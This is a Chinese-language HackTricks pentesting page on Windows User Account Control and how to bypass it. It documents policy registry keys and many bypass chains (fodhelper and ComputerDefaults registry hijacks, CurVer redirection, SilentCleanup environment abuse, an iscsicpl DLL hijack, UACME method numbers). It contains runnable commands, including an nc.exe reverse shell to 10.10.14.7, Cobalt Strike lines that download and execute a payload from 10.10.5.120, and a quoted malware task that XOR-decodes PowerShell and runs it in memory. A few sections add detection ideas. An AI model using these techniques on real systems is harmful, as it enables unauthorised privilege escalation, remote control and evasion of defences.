# <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - 用户帐户控制

{{#include ../../banners/hacktricks-training.md}}

## UAC

[用户帐户控制 (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) 是一项功能，可在**执行需要提升权限的操作时提示用户确认**。应用程序具有不同的`integrity`级别，而具有**高完整性级别**的程序可以执行**可能危及系统安全的操作**。启用 UAC 后，应用程序和任务始终**在非管理员帐户的安全上下文中运行**，除非管理员明确授权这些应用程序/任务以管理员级别的权限访问系统并运行。这是一项便利功能，可保护管理员免受意外更改的影响，但不被视为安全边界。<sup>[[2]](#references)</sup>

有关完整性级别的更多信息：


{{#ref}}
../windows-local-privilege-escalation/integrity-levels.md
{{#endref}}

启用 UAC 后，管理员用户会获得 2 个令牌：一个标准用户令牌，用于以中等完整性级别执行常规操作；另一个令牌则具有管理员权限。

此[页面](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works)深入介绍了 UAC 的工作原理，包括登录过程、用户体验、以及 UAC 架构。<sup>[[2]](#references)</sup>管理员可以使用安全策略，根据组织的具体需求在本地配置 UAC 的工作方式（使用 secpol.msc）， 也可以在 Active Directory 域环境中通过组策略对象 (GPO) 配置并推送这些设置。各种设置的详细说明请见[此处](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings)。UAC 有 10 项可配置的组策略设置。下表提供了更多详细信息：

| 组策略设置                                                                                                                                                                                                                                                                                                                                                           | 注册表项                | 默认设置                                              |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | --------------------------- | ------------------------------------------------------------ |
| [用户帐户控制：内置管理员帐户的管理员批准模式](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-admin-approval-mode-for-the-built-in-administrator-account)                                                                                                           | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\FilterAdministratorToken`   | `0`（已禁用）                                             |
| [用户帐户控制：管理员批准模式下管理员的权限提升提示行为](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-administrators-in-admin-approval-mode)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` | `5`（在安全桌面上提示用户确认非 Windows 二进制文件） |
| [用户帐户控制：标准用户的权限提升提示行为](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-standard-users)                                                                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorUser`  | `1`（在安全桌面上提示输入凭据）         |
| [用户帐户控制：检测应用程序安装并提示提升权限](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-detect-application-installations-and-prompt-for-elevation)                                                                                                 | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableInstallerDetection`   | `1`（已启用；在 Enterprise 版中默认禁用）           |
| [用户帐户控制：仅提升已签名并经过验证的可执行文件](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-executables-that-are-signed-and-validated)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ValidateAdminCodeSignatures` | `0`（已禁用）                                             |
| [用户帐户控制：仅提升安装在安全位置的 UIAccess 应用程序](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-uiaccess-applications-that-are-installed-in-secure-locations)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableSecureUIAPaths`       | `1`（已启用）                                              |
| [用户帐户控制：以管理员批准模式运行所有管理员](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-run-all-administrators-in-admin-approval-mode)                                                                                                                            | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA`                  | `1`（已启用）                                              |
| [用户帐户控制：允许 UIAccess 应用程序在不使用安全桌面的情况下请求提升权限](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-allow-uiaccess-applications-to-prompt-for-elevation-without-using-the-secure-desktop)                                   | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableUIADesktopToggle`     | `0`（已禁用）                                             |
| [用户帐户控制：请求提升权限时切换到安全桌面](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-switch-to-the-secure-desktop-when-prompting-for-elevation)                                                                               | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\PromptOnSecureDesktop`      | `1`（已启用）                                              |
| [用户帐户控制：将文件和注册表写入失败虚拟化到每个用户的位置](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-virtualize-file-and-registry-write-failures-to-per-user-locations)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableVirtualization`       | `1`（已启用）                                              |

### <span class="translation-source-anchor" id="policies-for-installing-software-on-windows"></span>Windows 软件安装策略

默认情况下，**本地安全策略**（大多数系统上的“secpol.msc”）配置为**阻止非管理员用户安装软件**。这意味着，即使非管理员用户可以下载软件安装程序，也无法在没有管理员帐户的情况下运行它。

### <span class="translation-source-anchor" id="registry-keys-to-force-uac-to-ask-for-elevation"></span>通过注册表项强制 UAC 请求提升权限

作为没有管理员权限的标准用户，你可以确保当“标准”帐户尝试执行某些操作时，**UAC 会提示输入凭据**。此操作需要修改某些**注册表项**，这需要管理员权限，除非存在**UAC 绕过**漏洞，或者攻击者已经以管理员身份登录。

即使用户属于**管理员**组，这些更改也会强制用户在执行管理操作时**重新输入帐户凭据**。

**实际上，只有在你已经获得提升权限的令牌、存在 UAC 绕过漏洞，或存在允许你修改这些项的错误配置时，这才有用；否则，注册表写入操作本身就会被阻止。**

必须更改的注册表项和值如下（括号中为默认值）：

- `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`:
  - `ConsentPromptBehaviorUser` = 1 (3)
  - `ConsentPromptBehaviorAdmin` = 1 (5)
  - `PromptOnSecureDesktop` = 1 (1)

也可以通过“本地安全策略”工具手动完成此操作。更改后，执行管理操作时，系统会提示用户重新输入凭据。

### <span class="translation-source-anchor" id="note"></span>注意

**用户帐户控制不是安全边界。** 因此，标准用户无法突破其帐户限制并获得管理员权限，除非利用本地权限提升漏洞。

### <span class="translation-source-anchor" id="ask-for-full-computer-access-to-a-user"></span>向用户请求“对计算机的完全访问权限”

```powershell
hostname | Set-Clipboard
Enable-PSRemoting -SkipNetworkProfileCheck -Force

cd C:\Users\hacedorderanas\Desktop
New-PSSession -Name "Case ID: 1527846" -ComputerName hostname
Enter-PSSession -ComputerName hostname
```

### <span class="translation-source-anchor" id="uac-privileges"></span>UAC 权限

- Internet Explorer 保护模式会使用完整性检查，防止高完整性级别的进程（例如 Web 浏览器）访问低完整性级别的数据（例如 Internet 临时文件夹）。这是通过使用低完整性令牌运行浏览器来实现的。当浏览器尝试访问存储在低完整性区域中的数据时，操作系统会检查进程的完整性级别，并据此允许访问。此功能有助于防止远程代码执行攻击者访问系统上的敏感数据。
- 用户登录 Windows 时，系统会创建一个访问令牌，其中包含该用户的权限列表。权限是指用户权利和能力的组合。令牌还包含用户凭据列表，这些凭据用于向计算机和网络资源验证用户身份。

### <span class="translation-source-anchor" id="autoadminlogon"></span>自动登录

若要将 Windows 配置为在启动时自动登录特定用户，请设置 **`AutoAdminLogon` 注册表项**。这适用于自助服务终端环境或测试用途。请仅在安全的系统上使用此功能，因为它会在注册表中暴露密码。

使用注册表编辑器或 `reg add` 设置以下项：

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`:
  - `AutoAdminLogon` = 1
  - `DefaultUsername` = 用户名
  - `DefaultPassword` = 密码

若要恢复正常的登录行为，请将 `AutoAdminLogon` 设置为 0。

## <span class="translation-source-anchor" id="uac-bypass"></span>绕过 UAC

> [!TIP]
> 请注意，如果你可以图形化访问受害者的计算机，绕过 UAC 很简单，因为 UAC 提示出现时，只需点击“是”即可

在以下情形下需要绕过 UAC：**UAC 已启用、进程在中完整性上下文中运行，并且用户属于管理员组**。

需要指出的是，如果 UAC 处于最高安全级别（始终通知），绕过它会比处于其他任何级别（默认）**困难得多。**

### <span class="translation-source-anchor" id="fast-triage-from-a-medium-integrity-shell"></span>从中完整性 Shell 快速分诊

尝试绕过之前，请确认当前情形符合条件，并将主机版本映射到已知的可行方法：

```powershell
whoami /groups
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v PromptOnSecureDesktop
powershell -c "Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | select ProductName,DisplayVersion,CurrentBuild,UBR"
schtasks /Query /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
```

实用说明：
- 如果 `EnableLUA=0`，则无需绕过：任何管理员令牌都可以直接请求高完整性级别。
- `ConsentPromptBehaviorAdmin=2` 或 `5` 是自动提升 / 基于 COM 的绕过方法的常见适用情形。
- `Always Notify`会提高门槛，但仍应针对确切的版本进行测试，而不要直接假定会失败：UACME 仍在跟踪一些兼容于 `AlwaysNotify compatible` 的方法，这些方法适用于较新的 Windows 版本。<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="uac-disabled"></span>UAC 已禁用

如果 UAC 已禁用（`ConsentPromptBehaviorAdmin` 为 **`0`**），你可以使用类似以下的方法**以管理员权限执行反向 Shell**（高完整性级别）：

```bash
#Put your reverse shell instead of "calc.exe"
Start-Process powershell -Verb runAs "calc.exe"
Start-Process powershell -Verb runAs "C:\Windows\Temp\nc.exe -e powershell 10.10.14.7 4444"
```

#### <span class="translation-source-anchor" id="uac-bypass-with-token-duplication"></span>通过令牌复制绕过 UAC

- [https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/](https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/)
- [https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html](https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html)

### <span class="translation-source-anchor" id="local-rpc--reusable-debug-object"></span>本地 RPC + 可重用的调试对象

AppInfo 本地 RPC 接口 `201ef99a-7fa0-444c-9399-19ba84f12a1a` 可以创建启用了调试功能的进程。在同一线程上通过调试方式创建的进程会共享该线程的调试对象；创建调试事件会携带一个完全访问权限的进程句柄，即使 RPC 结果本身只授予有限访问权限。这使调试对象重用成为管理员组中中等完整性级别成员可利用的 UAC 原语。<sup>[[11]](#references)[[12]](#references)</sup>

一种实用的利用链如下：<sup>[[11]](#references)[[12]](#references)</sup>

1. 调用本地 RPC 方法（直接调用或通过 `NdrAsyncClientCall`），创建一个启用了调试功能的非提权牺牲进程。
2. 使用 `NtQueryInformationProcess` 查询 `ProcessDebugObjectHandle`，通过 `NtRemoveProcessDebug` 将其分离，保留该对象，然后终止牺牲进程。
3. 使用同一个 RPC 接口创建一个受信任的自动提权进程，然后通过 `DbgUiSetThreadDebugObject` 将保存的对象关联到调用线程。
4. 调用 `WaitForDebugEvent` 并获取 `CREATE_PROCESS_DEBUG_EVENT` 中的进程句柄；继续执行前，使用 `NtDuplicateObject` 复制该句柄。
5. 将复制的句柄传递给 `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, ...)`，并使用扩展启动信息结构启动有效载荷。这样既能重用提权进程上下文，也能让子进程拥有看似可信的父子关系。

应关注这一连串短促的行为，而不只是自动提权二进制文件：本地 AppInfo RPC 创建进程、查询 `ProcessDebugObjectHandle`、分离/重新附加调试器、紧接着出现创建调试事件、复制句柄， 以及记录的父进程与执行创建 API 的进程不一致的子进程。<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="very-basic-uac-bypass-full-file-system-access"></span>**极其**基础的 UAC“绕过”（完整文件系统访问权限）

如果你拥有一个属于 Administrators 组的用户 Shell，就可以通过 SMB 将 **C$** 共享挂载到本地新建的磁盘上，从而**访问文件系统中的所有内容**（甚至包括 Administrator 的主目录）。

> [!WARNING]
> **看来这个技巧已经不起作用了**

```bash
net use Z: \\127.0.0.1\c$
cd C$

#Or you could just access it:
dir \\127.0.0.1\c$\Users\Administrator\Desktop
```

### <span class="translation-source-anchor" id="uac-bypass-with-cobalt-strike"></span>使用 Cobalt Strike 绕过 UAC

只有在 UAC 未设置为最高安全级别时，Cobalt Strike 技术才有效

```bash
# UAC bypass via token duplication
elevate uac-token-duplication [listener_name]
# UAC bypass via service
elevate svc-exe [listener_name]

# Bypass UAC with Token Duplication
runasadmin uac-token-duplication powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
# Bypass UAC with CMSTPLUA COM interface
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
```

**Empire** 和 **Metasploit** 也有多个用于**绕过** **UAC**的模块。

### <span class="translation-source-anchor" id="elevated-com-interfaces-icmluautil--cmstplua"></span>提权 COM 接口（`ICMLuaUtil` / `CMSTPLUA`）

在现代版本中，自动提权 COM 对象仍是切实可行的 UAC 攻击面。UACME 仍将 `ICMLuaUtil` 列为适用于当前 Windows 分支的方法；攻击工具也在不断改进对 `CMSTPLUA` 的利用方式，将交互式桌面进程、64 位执行，有时还会在调用 COM Elevation Moniker 之前伪装 PEB/进程。<sup>[[3]](#references)</sup>

实用建议：
- 优先在用户的**交互式会话**中使用**64 位**进程（通常是`explorer.exe`或其子进程）。
- 如果原始 shell 失败，请改用 BOF / UACME 实现重试，而不是使用简单的`CreateProcess`封装器。
- 请做好准备：子进程会在**单独的高权限进程**中执行；许多 BOF 不会在当前 beacon 中直接提权。

### KRBUACBypass

文档和工具：[https://github.com/wh0amitz/KRBUACBypass](https://github.com/wh0amitz/KRBUACBypass)

### <span class="translation-source-anchor" id="uac-bypass-exploits"></span>UAC 绕过漏洞利用

[**UACME**](https://github.com/hfiref0x/UACME) 是一套 UAC 绕过技术集合。使用 Visual Studio 或 MSBuild 编译；构建过程会生成多个可执行文件（例如 `Source\Akagi\output\x64\Debug\Akagi.exe`），因此请根据目标版本选择合适的方法。<sup>[[3]](#references)</sup>\
请谨慎操作：某些绕过方法会启动可见程序或提示，可能引起用户注意。<sup>[[3]](#references)</sup>

UACME 标注了**每种技术开始生效时对应的构建版本**。<sup>[[3]](#references)</sup>你可以搜索适用于你所用版本的技术：

```powershell
PS C:\> [environment]::OSVersion.Version

Major  Minor  Build  Revision
-----  -----  -----  --------
10     0      14393  0
```

此外，使用[此](https://en.wikipedia.org/wiki/Windows_10_version_history)页面可以根据构建版本查出 Windows 发行版本`1607`。

实用的工作流程是先**确定主机的构建版本**，再执行匹配的方法：

```cmd
python main.py --scan uac
Akagi64.exe 33 C:\Windows\System32\cmd.exe
```

- `WinPwnage`可以快速将本地构建版本与其已知的 UAC 方法进行比较，有助于迅速排除无效的 PoC。<sup>[[4]](#references)</sup>
- `UACME`仍是将绕过方法与精确构建版本对应起来的最佳公开目录。3.7.1 版新增了 83–85 号方法；前一版则针对**Windows 11 25H2**重新测试了现有方法。请重新检查方法表和发行说明，不要想当然地认为旧 PoC 仍然适用且无需修改。<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="always-notify-capable-wnfuiaccess-chains-uacme-371"></span>适用于“始终通知”的 WNF/UIAccess 链（UACME 3.7.1）

`Always Notify`并不能消除所有 UAC 绕过方法。UACME 3.7.1 实现了三种新的 x64 方法，它们将用户可控的环境变量/协议状态与高权限计划任务或 UIAccess 行为相结合，并将它们全部标记为`AlwaysNotify compatible`：<sup>[[3]](#references)[[9]](#references)</sup>

- **83 — UnifiedConsent：** 重定向`SystemRoot`，使 WNF 触发的`\Microsoft\Windows\ConsentUX\UnifiedConsent\UnifiedConsentSyncTask`令高权限`taskhostw.exe`侧载`unifiedconsent.dll`。UACME 记录该方法从 Windows 10 构建版本 19041 开始适用。
- **84 — TabTip：** 对 UIAccess `TabTip.exe`使用相同的环境变量原语；它会根据构建版本加载`windows.storage.dll`、`ApplicationTargetedFeatureDatabase.dll`或`rsaenh.dll`，然后从由此获得的高完整性 UIAccess 上下文中继续操作。UACME 记录该方法从 Windows 8.1 / Server 2016 开始适用。
- **85 — Narrator：** 劫持每用户的`feedback-hub`协议，使用`Alt+CapsLock+F`操作 Narrator，然后启动一个可写副本`osk.exe`，使其侧载`OskSupport.dll`。此方法需要交互式桌面，UACME 记录其适用范围从 Windows 10 1809 / Server 2019 开始。

按照 UACME 文档构建 payload 单元和 Akagi 后，调用对应的方法编号（可选命令默认为`cmd.exe`）：

```cmd
Akagi64.exe 83 C:\Windows\System32\cmd.exe
Akagi64.exe 84 C:\Windows\System32\cmd.exe
Akagi64.exe 85 C:\Windows\System32\cmd.exe
```

方法 84 和 85 依赖 UIAccess/桌面交互，因此不要指望它们在会话 0 或非交互式服务 shell 中无需修改就能运行。这三种方法都会操纵环境变量/协议状态并暂存 DLL；请检查其实现，并在测试后清除这些残留文件。<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="quick-assist-webview2-loader-override-always-notify"></span>Quick Assist WebView2 加载器覆盖（始终通知）

在经典 UAC 中，即使设置为**始终通知**，已签名的 UIAccess `QuickAssist.exe` 也能在不显示同意提示的情况下启动。其 WebView2 加载器接受按用户设置的 `HKCU\Software\Policies\Microsoft\Edge\WebView2\BrowserExecutableFolder` 覆盖项，该项是一个 `QuickAssist.exe` 字符串值，指向所选文件夹。如果该文件夹在 `EBWebView\x64\EmbeddedBrowserWebView.dll` 处包含攻击者 DLL（32 位版本则为 `x86`），该 DLL 就会加载到高完整性 UIAccess 进程中。这**还不是管理员令牌**：要获得管理员权限，可转而利用同一桌面上带有窗口的现有高完整性进程，或启动一个可访问的提升权限任务来创建这样的进程， 使用 [UIAccess 窗口挂钩/进程句柄工作流](../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md#why-uiaccess-enables-an-admin-protection-escape)。<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup>

原始 PoC 会打包 WebView2 DLL 和版本资源，写入临时覆盖项，启动 `ms-quick-assist:`，然后移除其生成的文件。构建 PoC 及其示例 DLL，然后在安装了 Quick Assist 和 WebView2 的交互式客户端会话中进行测试；UACME 中的**方法 81**是另一种实现。不要假设这在当前的**管理员保护**版本中有效：Microsoft 已将 UIAccess 启动方式改为使用经过筛选的影子管理员令牌， 从而移除了此加载器覆盖项对共享用户配置文件的前提条件。<sup>[[17]](#references)[[3]](#references)[[19]](#references)</sup>

```cmd
QuickAssist_UAC_Bypass.exe OskSupport.dll
```

### <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack"></span>UAC 绕过 – fodhelper.exe（注册表劫持）

受信任的二进制文件 `fodhelper.exe` 在现代 Windows 系统上会自动提升权限。启动后，它会查询下方的每用户注册表路径，但不会验证 `DelegateExecute` 动词。在该路径下植入命令，即可让中等完整性级别的进程（用户属于 Administrators 组）在不触发 UAC 提示的情况下启动高完整性级别的进程。

fodhelper 查询的注册表路径：
```text
HKCU\Software\Classes\ms-settings\Shell\Open\command
```

<details>
<summary>PowerShell 操作步骤（设置载荷，然后触发）</summary>

```powershell
# Optional: from a 32-bit shell on 64-bit Windows, spawn a 64-bit PowerShell for stability
C:\\Windows\\sysnative\\WindowsPowerShell\\v1.0\\powershell -nop -w hidden -c "$PSVersionTable.PSEdition"

# 1) Create the vulnerable key and values
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force | Out-Null

# 2) Set default command to your payload (example: reverse shell or cmd)
# Replace <BASE64_PS> with your base64-encoded PowerShell (or any command)
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -e <BASE64_PS>" -Force

# 3) Trigger auto-elevation
Start-Process -FilePath "C:\\Windows\\System32\\fodhelper.exe"

# 4) (Recommended) Cleanup
Remove-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open" -Recurse -Force
```

</details>
Notes:
- 当前用户属于 Administrators 组，且 UAC 级别为默认/宽松设置时有效（不适用于启用了额外限制的“始终通知”设置）。
- 在 64 位 Windows 上，可使用 `sysnative` 路径从 32 位进程启动 64 位 PowerShell。
- 载荷可以是任意命令（PowerShell、cmd 或 EXE 路径）。为保持隐蔽，请避免使用会弹出提示的界面。

#### <span class="translation-source-anchor" id="computerdefaultsexe-trigger-for-the-same-ms-settings-handler"></span>使用 `ComputerDefaults.exe` 触发相同的 `ms-settings` 处理程序

`ComputerDefaults.exe` 会解析与 `fodhelper.exe` 相同的每用户 `ms-settings\Shell\Open\command` 关联。<sup>[[13]](#references)[[14]](#references)</sup>在设置好上方的默认命令和空的 `DelegateExecute` 值后， 可使用 `Start-Process "$env:WINDIR\System32\ComputerDefaults.exe"` 作为替代触发方式；无需重复设置注册表。<sup>[[13]](#references)[[14]](#references)</sup>上文 `fodhelper.exe` 说明中关于中等完整性级别管理员及 UAC 策略的前提条件仍然适用。<sup>[[2]](#references)[[3]](#references)</sup> UACME 从 Windows 10 RS4（内部版本 17134）开始收录此触发方式，因此请在目标版本上验证。<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="curverextension-hijack-variant-hkcu-only"></span>CurVer/扩展名劫持变体（仅限 HKCU）

近期滥用 `fodhelper.exe` 的样本会避开 `DelegateExecute`，转而通过每用户的 `CurVer` 值**重定向 `ms-settings` ProgID**。自动提升权限的二进制文件仍会在 `HKCU` 下解析处理程序，因此无需管理员令牌即可植入这些键：<sup>[[5]](#references)</sup>

```powershell
# Point ms-settings to a custom extension (.thm) and map that extension to our payload
New-Item -Path "HKCU:\Software\Classes\.thm\Shell\Open" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\.thm\Shell\Open\command" -Name "(default)" -Value "C:\\ProgramData\\rKXujm.exe" -Force | Out-Null
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings" -Name "CurVer" -Value ".thm" -Force

Start-Process "C:\\Windows\\System32\\fodhelper.exe"   # auto-elevates and runs rKXujm.exe
```

获得提升的权限后，恶意软件通常会将 `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` 设为 `0`，以**关闭后续提示**，然后采取其他防御规避措施（例如， `Add-MpPreference -ExclusionPath C:\ProgramData`），并重新创建持久化机制，以高完整性级别运行。典型的持久化任务会将**XOR 加密的 PowerShell 脚本**存储在磁盘上，并每小时在内存中解码并执行一次：<sup>[[5]](#references)</sup>

```powershell
schtasks /create /sc hourly /tn "OneDrive Startup Task" /rl highest /tr "cmd /c powershell -w hidden $d=[IO.File]::ReadAllBytes('C:\ProgramData\VljE\zVJs.ps1');$k=[Text.Encoding]::UTF8.GetBytes('Q');for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i]-bxor$k[$i%$k.Length]};iex ([Text.Encoding]::UTF8.GetString($d))"
```

此变体仍会清理投放器，仅留下暂存的载荷，因此检测需要监控 **`CurVer` 劫持**、`ConsentPromptBehaviorAdmin` 篡改、创建 Defender 排除项，或在内存中解密 PowerShell 的计划任务。<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="uac-bypass-via-silentcleanup-task-hkcuenvironmentwindir"></span>通过 `SilentCleanup` 任务绕过 UAC（`HKCU\Environment\windir`）

`SilentCleanup` 会以最高权限启动 `cleanmgr.exe`，并从用户环境中展开 `%windir%`。如果你能控制 `HKCU\Environment\windir`，就可以将该变量展开结果重定向到任意命令，从而在不出现同意对话框的情况下获得高完整性级别权限。<sup>[[8]](#references)</sup>由于 UACME 仍将此技术列为有效技术，且近期的问题跟踪记录显示 Windows 11 24H2 可能只需稍作引号调整，因此在较新的 版本上仍值得测试。<sup>[[3]](#references)</sup>

```cmd
reg add "HKCU\Environment" /v windir /d "cmd.exe /c start powershell.exe" /f
schtasks /Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
reg delete "HKCU\Environment" /v windir /f
```

如果在该版本上任务会给路径加引号，可尝试让载荷以引号结尾（例如 `cmd.exe"`）。测试后务必清理 `HKCU\Environment\windir`。

#### <span class="translation-source-anchor" id="more-uac-bypass"></span>更多 UAC 绕过方法

许多利用 UI 流程、COM 对象或桌面交互的经典 UAC 绕过方法，都需要与受害者建立**完整的交互式会话**；常见的 `nc.exe` shell 或在**会话 0**中运行的服务通常并不足够。

通常可以通过 **meterpreter** 会话解决这个问题。迁移到**会话**值为 **1** 的**进程**：

![将 ms-settings 指向自定义扩展名 (.thm)，并将该扩展名映射到我们的 payload——更多 UAC 绕过：可通过 meterpreter 会话实现。迁移到 Session 为……的进程](<../../images/image (863).png>)

（_explorer.exe_ 应该可以）

### <span class="translation-source-anchor" id="uac-bypass-with-gui"></span>使用 GUI 绕过 UAC

如果你能访问**图形界面（GUI），只需在 UAC 提示出现时接受它**；实际上并不需要采用技术手段绕过。因此，获取 GUI 会话通常就足以消除 UAC 带来的实际阻碍。

此外，如果你获得了他人正在使用的 GUI 会话（可能是通过 RDP），其中可能有**一些以管理员身份运行的工具**，你可以直接从这些工具中**运行**例如 **cmd**，并**以管理员身份**执行 而无需再次看到 UAC 提示，例如 [**https://github.com/oski02/UAC-GUI-Bypass-appverif**](https://github.com/oski02/UAC-GUI-Bypass-appverif)。这样可能会更加 **隐蔽**。

### <span class="translation-source-anchor" id="noisy-brute-force-uac-bypass"></span>高噪声的 UAC 暴力绕过

如果可以接受产生噪声，可以使用 [**ForceAdmin**](https://github.com/Chainski/ForceAdmin) 等工具反复请求提升权限，直到用户接受为止。

### <span class="translation-source-anchor" id="your-own-bypass---basic-uac-bypass-methodology"></span>自行绕过——UAC 绕过基本方法

查看 **UACME** 后你会发现，**许多 UAC 绕过方法都利用 DLL 劫持**（通常是让提升权限的二进制文件从可写路径加载攻击者控制的 DLL）。[阅读本文，了解如何查找 DLL 劫持漏洞](../windows-local-privilege-escalation/dll-hijacking/index.html)。

1. 找到一个会**自动提升权限**的二进制文件（确认执行时它以高完整性级别运行）。
2. 使用 procmon 查找可能存在**DLL 劫持**漏洞的“**NAME NOT FOUND**”事件。
3. 你可能需要将 DLL **写入**某些**受保护路径**（例如 C:\Windows\System32），但你没有写入权限。你可以通过以下方式绕过这一限制：
   1. **wusa.exe**：适用于 Windows 7、8 和 8.1。它可以将 CAB 文件的内容解压到受保护路径中（因为该工具以高完整性级别运行）。
   2. **IFileOperation**：适用于 Windows 10。
4. 准备一个**脚本**，将你的 DLL 复制到受保护路径中，然后执行存在漏洞且会自动提升权限的二进制文件。

### <span class="translation-source-anchor" id="another-uac-bypass-technique"></span>另一种 UAC 绕过技术

包括监视**自动提升权限的二进制文件**是否尝试从**注册表**中**读取**将要**执行**的**二进制文件**或**命令**的**名称/路径**（如果该 该二进制文件在 **HKCU** 中搜索此信息）。

### <span class="translation-source-anchor" id="uac-bypass-via-syswow64iscsicplexe--user-path-dll-hijack"></span>通过 `SysWOW64\iscsicpl.exe` + 用户 `PATH` DLL 劫持绕过 UAC

32 位的 `C:\Windows\SysWOW64\iscsicpl.exe` 是一个**自动提升权限**的二进制文件，可利用搜索顺序加载 `iscsiexe.dll`。如果你能将恶意的 `iscsiexe.dll` 放入**用户可写**文件夹，然后修改当前用户的 `PATH`（例如通过 `HKCU\Environment\Path`），使该文件夹成为搜索路径， Windows 可能会在提升权限的 `iscsicpl.exe` 进程中加载攻击者的 DLL，**而不显示 UAC 提示**。<sup>[[1]](#references)[[6]](#references)</sup>

实用说明：
- 当当前用户属于 **Administrators** 组，但由于 UAC 而以 **Medium Integrity** 级别运行时，这很有用。
- 对于此绕过，相关的是 **SysWOW64** 中的副本。应将 **System32** 中的副本视为独立二进制文件，并单独验证其行为。
- 此技术结合了 **自动提权** 和 **DLL 搜索顺序劫持**，因此，可以使用验证其他 UAC 绕过方法时采用的相同 ProcMon 工作流，来确认是否缺少 DLL 加载。

最简流程：

```cmd
copy iscsiexe.dll %TEMP%\iscsiexe.dll
reg add "HKCU\Environment" /v Path /t REG_SZ /d "%TEMP%" /f
C:\Windows\System32\cmd.exe /c C:\Windows\SysWOW64\iscsicpl.exe
```

检测思路：
- 如果执行 `reg add` / 写入注册表 `HKCU\Environment\Path` 后立即执行 `C:\Windows\SysWOW64\iscsicpl.exe`，则发出警报。
- 搜寻位于 **用户可控**位置（例如 `%TEMP%` 或 `%LOCALAPPDATA%\Microsoft\WindowsApps`）的 `iscsiexe.dll`。
- 将 `iscsicpl.exe` 的启动与异常子进程，或从正常 Windows 目录之外加载的 DLL 关联起来。

